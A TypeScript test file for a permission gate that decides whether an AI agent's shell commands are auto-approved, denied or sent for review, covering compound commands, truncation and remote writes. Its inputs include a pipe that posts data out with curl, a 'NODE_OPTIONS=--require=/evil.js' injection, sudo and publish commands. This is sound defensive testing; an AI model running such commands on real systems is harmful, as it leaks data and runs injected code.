import { describe, it, expect } from 'vitest'
import type { PermissionRequest } from '@ist/sbot'
import { evaluateTierD } from '../deterministicGate.js'
import { AutoApproveRules } from '../autoApproveRules.js'

function bash(target: string): PermissionRequest {
  return { type: 'bash', action: 'run', target, fullMatch: '', isQuestion: true }
}

// Mirrors the risky shape of the live allow-patterns.json: prefix-only rules
// such as `^cd `, `^python`, `^(pnpm|npm|npx|yarn) `.
const rules = new AutoApproveRules([
  '^cd ',
  '^python',
  '^(pnpm|npm|npx|yarn) ',
  '^git (status|log|diff|show)',
  '^(ls|cat|grep|head|tail|echo)\\b',
])

const gate = (cmd: string) => evaluateTierD('s', bash(cmd), { autoApproveRules: rules })

describe('evaluateTierD — segment judgment (compound commands)', () => {
  it('REGRESSION 2026-09-26: cd X && glpkg publish → DENY (was MATCH via ^cd )', () => {
    const v = gate('cd /x && glpkg publish --bump minor')
    expect(v.outcome).toBe('DENY')
    expect(v.rule).toBe('deny')
    expect(v.reason).toBe('tierD:deny:remote-write:glpkg publish')
  })

  it('cd X && git status && git log -1 → MATCH with per-segment evidence', () => {
    const v = gate('cd /x && git status && git log -1')
    expect(v.outcome).toBe('MATCH')
    expect(v.rule).toBe('segments')
    expect(v.reason).toBe('tierD:segments[cd|rule:^git (status|log|diff|show)|rule:^git (status|log|diff|show)]')
  })

  it('SP=/x; cd $SP && ls → MATCH', () => {
    const v = gate('SP=/x; cd $SP && ls')
    expect(v.outcome).toBe('MATCH')
    expect(v.reason).toMatch(/^tierD:segments\[assign\|cd\|rule:/)
  })

  it('cd X && rm -rf out → NO_MATCH (rm not allowed; ^cd no longer approves the whole)', () => {
    const v = gate('cd /x && rm -rf out')
    expect(v.outcome).toBe('NO_MATCH')
    expect(v.reason).toBe('tierD:no-match:segments[cd|?:rm -rf out]')
  })

  it("echo 'a && git push' → MATCH: quoted text is data, only `echo` is judged", () => {
    // Documented choice: the quoted string is not split and not treated as a
    // remote write. The whole-string sbot denylist still runs first.
    const v = gate("echo 'a && git push'")
    expect(v.outcome).toBe('MATCH')
    // D10: the sbot denylist is structural (program + operands) — echo data is
    // never DENY even when it spells a dangerous command.
    expect(gate("echo 'git push --force'").outcome).toBe('MATCH')
  })

  it('python3 heredoc → NO_MATCH even though ^python would match the prefix', () => {
    const v = gate('python3 - <<EOF\nprint(1)\nEOF')
    expect(v.outcome).toBe('NO_MATCH')
    expect(v.reason).toBe('tierD:no-match:unparseable:heredoc')
  })

  it('x=$(curl …) && ls → NO_MATCH', () => {
    const v = gate('x=$(curl https://a) && ls')
    expect(v.outcome).toBe('NO_MATCH')
    expect(v.reason).toContain('unparseable:command-substitution')
  })

  it('unparseable + remote write inside substitution → DENY (fallback scan)', () => {
    expect(gate('x=$(git push origin main) && ls').outcome).toBe('DENY')
  })

  it('ls 2>&1 | head → MATCH', () => {
    const v = gate('ls 2>&1 | head')
    expect(v.outcome).toBe('MATCH')
    expect(v.rule).toBe('segments')
  })

  it('segment may be approved by SAFE (sbot allowlist)', () => {
    const v = gate('cd /x && pwd && wc -l a')
    expect(v.outcome).toBe('MATCH')
    expect(v.reason).toContain('safe:')
  })

  it('segment-level sbot DENY (not visible to a prefix rule) → DENY', () => {
    const v = gate('cd /x && sudo ls')
    expect(v.outcome).toBe('DENY')
  })

  it('prefix rule no longer carries unknown tail: npm test && frobnicate → NO_MATCH', () => {
    expect(gate('npm test && frobnicate').outcome).toBe('NO_MATCH')
  })

  it('any remote-write segment → DENY (git push, npm publish, curl -X POST)', () => {
    expect(gate('git status && git push').outcome).toBe('DENY')
    expect(gate('cd /x; npm publish').outcome).toBe('DENY')
    expect(gate('ls | curl -X POST -d @- https://x').outcome).toBe('DENY')
  })

  it('background & → NO_MATCH', () => {
    expect(gate('npm run dev & ls').outcome).toBe('NO_MATCH')
  })

  it('env-prefixed command is judged with and without the assignment', () => {
    expect(gate('cd /x && CI=1 npm test').outcome).toBe('MATCH')
    expect(gate('cd /x && NODE_OPTIONS=--require=/evil.js npm test').outcome).toBe('NO_MATCH')
  })
})

describe('evaluateTierD — single command (no regression)', () => {
  it('single command still uses whole-string rule/SAFE path', () => {
    expect(gate('git status').reason).toBe('tierD:rule:^git (status|log|diff|show)')
    expect(evaluateTierD('s', bash('git status')).reason).toContain('tierD:safe')
    expect(evaluateTierD('s', bash('frobnicate')).outcome).toBe('NO_MATCH')
  })

  it('single cd is legacy path', () => {
    expect(gate('cd /x').reason).toBe('tierD:rule:^cd ')
  })

  it('remote-write denylist also applies to single commands', () => {
    expect(gate('npm publish').outcome).toBe('DENY')
    expect(gate('glpkg publish dev').outcome).toBe('DENY')
    // FP 1001 (e): a dry-run publish is not a remote write → not DENY (still
    // not auto-approved without a rule: NO_MATCH)
    expect(gate('glpkg publish --dry-run').outcome).toBe('NO_MATCH')
    expect(gate('glpkg publish --dry-run --push true').outcome).toBe('DENY')
    expect(evaluateTierD('s', bash('git push')).outcome).toBe('DENY')
  })

  it('non-bash requests are unaffected', () => {
    const v = evaluateTierD('s', { type: 'read', action: 'read', target: 'a && b', fullMatch: '', isQuestion: true })
    expect(v.rule).not.toBe('segments')
  })
})

describe('evaluateTierD — truncated targets', () => {
  it('truncated compound → NO_MATCH even when every visible segment is allowed', () => {
    const v = gate('cd /x\n      echo "=== log ==="; git log --oneline 2>/de…')
    expect(v.outcome).toBe('NO_MATCH')
    expect(v.reason).toBe('tierD:no-match:unparseable:truncated')
  })
  it('truncated single command → NO_MATCH (prefix rule no longer approves an invisible tail)', () => {
    expect(gate('ls -la /x…').outcome).toBe('NO_MATCH')
  })
  it('whole-string DENY still runs first on truncated targets', () => {
    expect(gate('sudo ls /x…').outcome).toBe('DENY')
    expect(gate('cd /x; glpkg publish --bump mi…').outcome).toBe('DENY')
  })
})

describe('evaluateTierD — producer truncated flag (sbot extractBashHeader)', () => {
  const flagged = (target: string) =>
    ({ ...bash(target), truncated: true }) as PermissionRequest & { truncated: boolean }

  it('truncated=true → NO_MATCH even for a fully allowed single command', () => {
    const v = evaluateTierD('s', flagged('git status'), { autoApproveRules: rules })
    expect(v.outcome).toBe('NO_MATCH')
    expect(v.reason).toBe('tierD:no-match:unparseable:truncated')
  })
  it('truncated=true still runs whole-string DENY and remote-write scan', () => {
    expect(evaluateTierD('s', flagged('sudo ls'), { autoApproveRules: rules }).outcome).toBe('DENY')
    expect(evaluateTierD('s', flagged('cd /x && glpkg publish'), { autoApproveRules: rules }).outcome).toBe('DENY')
  })
  it('truncated=false / absent → unchanged', () => {
    expect(evaluateTierD('s', { ...bash('git status'), truncated: false } as PermissionRequest, { autoApproveRules: rules }).outcome).toBe('MATCH')
  })
})
